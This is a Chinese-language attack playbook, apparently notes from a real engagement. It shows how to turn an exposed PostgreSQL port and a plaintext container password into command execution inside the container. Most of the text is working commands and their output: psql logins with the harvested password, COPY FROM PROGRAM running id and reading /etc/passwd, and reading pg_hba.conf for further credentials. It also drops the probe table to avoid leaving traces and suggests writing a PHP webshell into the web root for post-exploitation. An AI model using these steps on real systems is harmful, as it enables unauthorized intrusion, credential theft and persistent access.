# PostgreSQL 5432 超级用户弱口令 → COPY FROM PROGRAM 容器内命令执行

## 0. 前置条件（三条同时成立才可打）
- 5432/TCP 从公网可达（docker-compose 常写成 `ports: ["5432:5432"]`，docker-proxy 监听 `0.0.0.0:5432`）。
- `pg_hba.conf` 末行放行任意来源，例如 `host all all all scram-sha-256`。
- 拿到超级用户口令；典型来源是容器环境变量 `POSTGRES_PASSWORD` 明文（docker-compose / .env / `docker inspect` 输出 / 同主机某个能读文件的面板接口）。

## 1. 判活
```bash
nc -nv TARGET 5432 -w 3          # PG 不主动发 banner，能连上即"端口活"
# 或
PGPASSWORD=x psql -h TARGET -p 5432 -U postgres -d postgres -c 'select 1' 2>&1 | head
#  - "password authentication failed" → 服务在、认证方式为口令，可继续投口令
#  - "no pg_hba.conf entry for host"  → 来源被拒，这条路走不通
```

## 2. 弱口令 + 权限验证（一步到位）
```bash
PGPASSWORD='stock_pass_2024' psql -h TARGET -p 5432 -U stock -d postgres -tAc \
  "select current_user, (select rolsuper from pg_roles where rolname=current_user), inet_server_addr(), version()"
# 命中回显：
#   stock|t|10.255.0.2|PostgreSQL 15.18 on x86_64-pc-linux-musl, compiled by gcc (Alpine 15.2.0) ...
# 判据：第二列 t（超级用户），第三列是容器内网 IP（说明前置是 docker-proxy/NAT），版本含 musl/Alpine 说明跑在容器里。
```

## 3. 命令执行（COPY ... FROM PROGRAM，仅超级用户可用）
```bash
export PGPASSWORD='stock_pass_2024'
psql -h TARGET -p 5432 -U stock -d postgres <<'SQL'
DROP TABLE IF EXISTS i557_probe;
CREATE TABLE i557_probe(c text);
COPY i557_probe FROM PROGRAM 'id; hostname; cat /etc/passwd | head -3';
SELECT * FROM i557_probe;
DROP TABLE i557_probe;
SQL
```
回显样例：
```
uid=70(postgres) gid=70(postgres) groups=70(postgres)
e6ad99047893
root:x:0:0:root:/root:/bin/sh
```
- `uid=70(postgres)` = 执行身份是容器内的 postgres 用户（非 root）。
- `hostname` 是容器 ID 短名，配合 3000/其它端口的 docker API 信息可确认容器拓扑。
- 探针表用完即 DROP，避免留痕。

## 4. 无回显时的替代读法
```sql
-- 命令输出重定向到文件再由数据库读回
COPY (SELECT 1) TO PROGRAM 'id > /tmp/.o 2>&1';
SELECT pg_read_file('/tmp/.o');            -- 需超级用户；9.x+ 也可用 pg_read_binary_file
-- 直接列目录 / 读配置（拿更多口令）
SELECT pg_ls_dir('.');
SELECT pg_read_file('/var/lib/postgresql/data/pg_hba.conf');
```
注意：`COPY ... FROM PROGRAM` 要求程序退出码 0，命令链最后一条失败会导致整条 COPY 报错；`TO PROGRAM` 无回显，必须配合 `pg_read_file`。

## 5. 口令从哪来（这次的真实路径）
同主机 3000 端口业务面板的 `/api/fs/read-text` 未授权/默认口令可读文件 → 读到 `docker inspect stock-postgres` 的环境变量：
```
POSTGRES_PASSWORD=stock_pass_2024
```
即「面板文件读取 → 容器 env 明文口令 → 数据库超级用户」的横向链。其它可搜位置：
```bash
# 若已有 shell/文件读
docker inspect <pg_container> | grep -i -A2 POSTGRES_PASSWORD
cat /path/docker-compose.yml /path/.env | grep -i postgres
```

## 6. 失败判读表
| 现象 | 原因 | 对策 |
|---|---|---|
| `no pg_hba.conf entry for host` | pg_hba 只放行内网 | 换内网跳板，或放弃直连 |
| `password authentication failed for user "x"` | 口令不对 / 用户不存在 | 换候选口令；先试 postgres、业务名、库名同名账号 |
| 认证成功但 `rolsuper=f` | 只是普通账号 | COPY PROGRAM 不可用，转 `pg_read_file`/建表/查业务数据 |
| `must be superuser or have privileges of pg_execute_server_program` | 15+ 需 pg_execute_server_program 角色 | 找 superuser 账号或 `grant pg_execute_server_program` |
| `COPY ... PROGRAM` 报 `program "..." failed` | 命令非 0 退出 / 容器缺该命令 | 拆分单条命令，用 `sh -c` 包裹 |
| 连接立刻 EOF | docker-proxy 在但容器停/端口未映射 | 重扫端口，确认 5432 是否为真 PG |

## 7. 影响与后利用
- 库为空（本次 `stock_analysis` 0 张用户表、`stock` 库不存在）时，价值主要在「公网可拿数据库超级用户 + 容器内命令执行」。
- 后利用方向：`pg_ls_dir`/`pg_read_file` 读 `/var/lib/postgresql/data`、`/etc/passwd`、业务配置；写文件用 `COPY (SELECT '<?php ...') TO '/var/www/html/x.php'`（容器内可写且映射到 web 根时直接 getshell）；读同网段其它容器（`inet_server_addr()` 与 `docker ps` 交叉）。
